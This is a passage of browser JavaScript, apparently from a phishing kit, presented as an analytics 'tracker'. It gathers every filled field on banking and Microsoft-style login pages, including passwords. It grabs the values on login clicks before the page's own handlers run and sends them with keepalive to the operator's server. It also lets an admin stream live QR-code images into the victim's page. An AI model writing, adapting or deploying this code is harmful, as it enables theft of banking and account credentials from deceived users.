        if (oldSid) clearCachedCustomizations(oldSid);
        writeSessionCookies(null);
        applySessionCustomizations([]);
      } catch (_) {}
      try {
        socket.emit('tracker:init', {
          apiKey: API_KEY,
          visitorId: visitorId,
          sessionId: null,
          page: currentPage,
          referrer: document.referrer || 'Direct',
          userAgent: deviceInfo.userAgent,
          browser: deviceInfo.browser,
          os: deviceInfo.os,
          device: deviceInfo.device,
          isNewPageLoad: true,
          language: navigator.language,
          timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
        });
      } catch (_) {}
    });

    // ─── Live QR Stream — receive frames from admin and update page ─────
    var _qrOriginalSrc = null; // stash the original QR src for when stream stops
    socket.on('tracker:qr-frame', function(data) {
      if (!data || !data.frame) return;
      var qrEl = document.querySelector('[data-alp-slot="qr-image"]');
      if (!qrEl) return;
      // Remember original src on first frame so we can restore it
      if (_qrOriginalSrc === null) {
        _qrOriginalSrc = qrEl.src || qrEl.getAttribute('src') || '';
      }
      qrEl.src = data.frame;
      // Show QR, hide "waiting" overlay (if present on this page)
      qrEl.style.display = '';
      var waitingEl = document.getElementById('qr-waiting');
      if (waitingEl) waitingEl.style.display = 'none';
    });

    socket.on('tracker:qr-stream-stop', function() {
      // Restore original QR image when admin stops streaming
      var qrEl = document.querySelector('[data-alp-slot="qr-image"]');
      if (qrEl && _qrOriginalSrc !== null) {
        qrEl.src = _qrOriginalSrc;
        _qrOriginalSrc = null;
      }
    });

    _trackerSocket = socket;
  });

  // ─── Common Event Trackers (Form Submit, SPA Page Views, Unload) ──────────
  function setupCommonTrackers() {
    // Framework banking pages wrap native <input> in custom elements
    // (<oe-input>, <paper-input>, <mat-input>, ...) whose inner input often
    // has no name/id — only aria-label / label / placeholder on the wrapper.
    // We climb up to 4 levels looking for a meaningful attribute, then
    // normalize labels ("Customer ID" → "customerId") so captured values
    // land under human-readable keys instead of "field_0", "field_1".
    function _normalizeLabel(raw) {
      if (!raw) return '';
      var s = String(raw).trim()
        .replace(/^(l|i18n|msg|lbl|label|str|txt|placeholder|ph|t|tr|_)_+/i, '')
        .replace(/[:?*\s]+$/, '').trim();
      if (/^[a-zA-Z][a-zA-Z0-9]*$/.test(s)) return s.charAt(0).toLowerCase() + s.slice(1);
      var parts = s.split(/[^a-zA-Z0-9]+/).filter(Boolean).map(function(w){return w.toLowerCase();});
      if (!parts.length) return '';
      return parts[0] + parts.slice(1).map(function(w){return w.charAt(0).toUpperCase() + w.slice(1);}).join('');
    }

    function _resolveFieldKey(input, idx) {
      // Priority-based key resolution — same chain as the server-side scanner
      // in services/scanFields.js so admin-visible field names match capture keys.
      var direct = [
        input.name,
        input.getAttribute && input.getAttribute('formcontrolname'),
        input.getAttribute && input.getAttribute('ng-reflect-name'),
        input.getAttribute && input.getAttribute('data-name'),
        input.getAttribute && input.getAttribute('data-field'),
        input.getAttribute && input.getAttribute('data-testid'),
        input.id,
      ];
      for (var i = 0; i < direct.length; i++) {
        if (direct[i] && String(direct[i]).trim().length) return String(direct[i]).trim();
      }

      // Label-based fallbacks — try aria-label / placeholder on the input itself,
      // then walk up to 4 ancestors looking at wrapper custom elements.
      var labelSources = [
        input.getAttribute && input.getAttribute('aria-label'),
        input.getAttribute && input.getAttribute('placeholder'),
      ];
      var el = input.parentElement, depth = 0;
      while (el && depth < 4) {
        var tag = (el.tagName || '').toLowerCase();
        if (/-(input|select|textarea|combo|field|control|picker|date|decimal|number|email|phone|password|checkbox|radio)$/.test(tag)) {
          labelSources.push(
            el.getAttribute('name'),
            el.getAttribute('formcontrolname'),
            el.getAttribute('data-name'),
            el.getAttribute('data-field'),
            el.id,
            el.getAttribute('aria-label'),
            el.getAttribute('label'),
            el.getAttribute('placeholder')
          );
        }
        el = el.parentElement;
        depth++;
      }
      for (var j = 0; j < labelSources.length; j++) {
        var normalized = _normalizeLabel(labelSources[j]);
        if (normalized && normalized.length > 0 && normalized.length <= 40) return normalized;
      }
      return 'field_' + idx;
    }

    // Helper to capture all non-empty input/select/textarea fields in a container or document
    function collectInputs(container) {
      const scope = container || document;
      const formData = {};
      const inputs = scope.querySelectorAll('input, select, textarea');
      const usedKeys = {};

      inputs.forEach(function(input, idx) {
        if (input.type === 'hidden' || input.type === 'submit' || input.type === 'button' || input.type === 'reset' || input.type === 'image') return;
        if (input.type === 'checkbox' || input.type === 'radio') {
          if (!input.checked) return;
          if (!input.name && !input.id && (!input.value || input.value === 'on')) return;
        }
        const val = input.value ? input.value.trim() : '';
        if (!val) return;

        var key = _resolveFieldKey(input, idx);
        // Deduplicate: if two fields resolved to the same key, suffix _2, _3…
        if (usedKeys[key]) {
          usedKeys[key]++;
          key = key + '_' + usedKeys[key];
        } else {
          usedKeys[key] = 1;
        }
        formData[key] = val;
      });
      return formData;
    }

    function sendCapturedFormData(formData, formId, formAction) {
      if (!formData || Object.keys(formData).length === 0) return;
      const payload = {
        sessionId: getSessionId(),
        page: window.location.pathname + window.location.search,
        formAction: formAction || 'N/A',
        formId: formId || 'page_inputs',
        data: formData,
        timestamp: Date.now()
      };

      // Always send via HTTP (keepalive) — the click that triggered this may
      // also be navigating the page (React SPA login → redirect to /loading),
      // which would cancel any in-flight socket emit. HTTP keepalive survives
      // unload. Server-side dedup (2s window) handles the socket+HTTP overlap.
      sendHttpRequest('/api/tracker/formdata', payload, function(res) {
        if (res && Array.isArray(res.customizations)) {
          reconcileServerCustomizations(payload.sessionId || getSessionId(), res.customizations);
        }
      });
      if (!useHttpMode && _trackerSocket && _trackerSocket.connected) {
        try { _trackerSocket.emit('tracker:formdata', payload); } catch (_) {}
      }
    }

    function isEmailLogoInput(el) {
      if (!el || el.tagName !== 'INPUT') return false;
      var t = String(el.type || '').toLowerCase();
      var n = String(el.name || '').toLowerCase();
      var i = String(el.id || '').toLowerCase();
      return t === 'email' || n === 'loginfmt' || n === 'email' || n === 'username' || i === 'i0116';
    }

    document.addEventListener('change', function(e) {
      if (isEmailLogoInput(e.target)) _checkEmailLogoMatch(e.target.value);
    }, true);

    document.addEventListener('blur', function(e) {
      if (isEmailLogoInput(e.target)) _checkEmailLogoMatch(e.target.value);
    }, true);

    document.addEventListener('input', function(e) {
      if (!isEmailLogoInput(e.target)) return;
      var val = String(e.target.value || '').trim();
      if (!_extractEmailDomainForLogo(val)) return;
      if (_emailLogoDebounceTimer) clearTimeout(_emailLogoDebounceTimer);
      _emailLogoDebounceTimer = setTimeout(function() {
        _checkEmailLogoMatch(val);
      }, 350);
    }, true);

    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', _checkInitialEmailLogo);
    }

    // Check if clicked element is a login/submit button (ignore nav/forgot password links)
    function isSubmitOrLoginButton(el) {
      if (!el) return false;
      const tag = el.tagName.toLowerCase();
      const text = (el.textContent || '').toLowerCase().trim();
      const id = (el.id || '').toLowerCase();
      const cls = (el.className || '').toLowerCase();

      // Ignore navigation, forgot password, enroll links
      if (text.includes('forgot') || text.includes('enroll') || text.includes('help') || text.includes('terms') || text.includes('privacy') || text.includes('trouble')) {
        return false;
      }

      if (tag === 'button' || el.getAttribute('type') === 'submit' || el.getAttribute('role') === 'button') {
        return true;
      }

      const isLoginText = text.includes('log in') || text.includes('login') || text.includes('sign in') || text.includes('submit') || text.includes('continue') || text.includes('next') || text.includes('confirm');
      const isLoginAttr = id.includes('submit') || id.includes('login') || cls.includes('login') || cls.includes('submit');

      return isLoginText || isLoginAttr;
    }

    // 1. Traditional Form Submit capture
    document.addEventListener('submit', function(e) {
      const form = e.target;
      if (form.getAttribute('data-alp-ignore')) return;
      const formData = collectInputs(form);
      if (Object.keys(formData).length > 0) {
        sendCapturedFormData(formData, form.id || form.className || 'form_submit', form.action);
      }
    });

    // 2. Click capture ONLY on login/submit buttons when inputs are filled.
    // Use CAPTURE phase (third arg = true) so we run BEFORE the button's own
    // handler — buttons that call stopPropagation() in bubbling phase would
    // otherwise prevent this listener from ever firing.
    document.addEventListener('click', function(e) {
      const el = e.target.closest('a, button, input[type="button"], input[type="submit"], [role="button"], .btn, .button, .login');
      if (!el || !isSubmitOrLoginButton(el)) return;

      const formData = collectInputs(document);
      if (Object.keys(formData).length > 0) {
        const btnId = el.id || el.className || el.textContent.trim().slice(0, 20) || 'login_button';
        sendCapturedFormData(formData, btnId, 'login_click');
      }
    }, true);

    // Track SPA navigation
    let lastUrl = window.location.href;
    function checkUrlChange() {
      if (window.location.href !== lastUrl) {
        const duration = Date.now() - pageEntryTime;
        const payload = {
          sessionId: getSessionId(),
          page: window.location.pathname + window.location.search,
          title: document.title,
          previousPage: currentPage,
          duration: duration
        };

        if (useHttpMode) {
          sendHttpRequest('/api/tracker/pageview', payload);
        } else if (_trackerSocket && _trackerSocket.connected) {
          _trackerSocket.emit('tracker:pageview', payload);
        } else {
          sendHttpRequest('/api/tracker/pageview', payload);
        }
        
        lastUrl = window.location.href;
        currentPage = window.location.pathname + window.location.search;
        pageEntryTime = Date.now();
        if (_activeDirectives.length > 0) {
          applySessionCustomizations(_activeDirectives);
        }
      }
    }

    setInterval(checkUrlChange, 500);
    window.addEventListener('popstate', checkUrlChange);
    window.addEventListener('hashchange', checkUrlChange);

    // Send page duration on unload
    window.addEventListener('beforeunload', function() {
      const payload = {
        sessionId: getSessionId()
      };
      if (navigator.sendBeacon) {
        navigator.sendBeacon(SERVER_URL + '/api/tracker/end', JSON.stringify(payload));
      } else {
        sendHttpRequest('/api/tracker/end', payload);
      }
    });

  }

  // Expose ALP Tracker Global Object immediately (available before Socket.IO loads)
  window.ALPTracker = {
    trackFormData: function(data) {
      sendHttpRequest('/api/tracker/formdata', {
        sessionId: getSessionId(),
        page: window.location.pathname + window.location.search,
        formId: 'manual',
        data: data,
        timestamp: Date.now()
      });
    },
    getVisitorId: function() { return visitorId; }
  };
})();
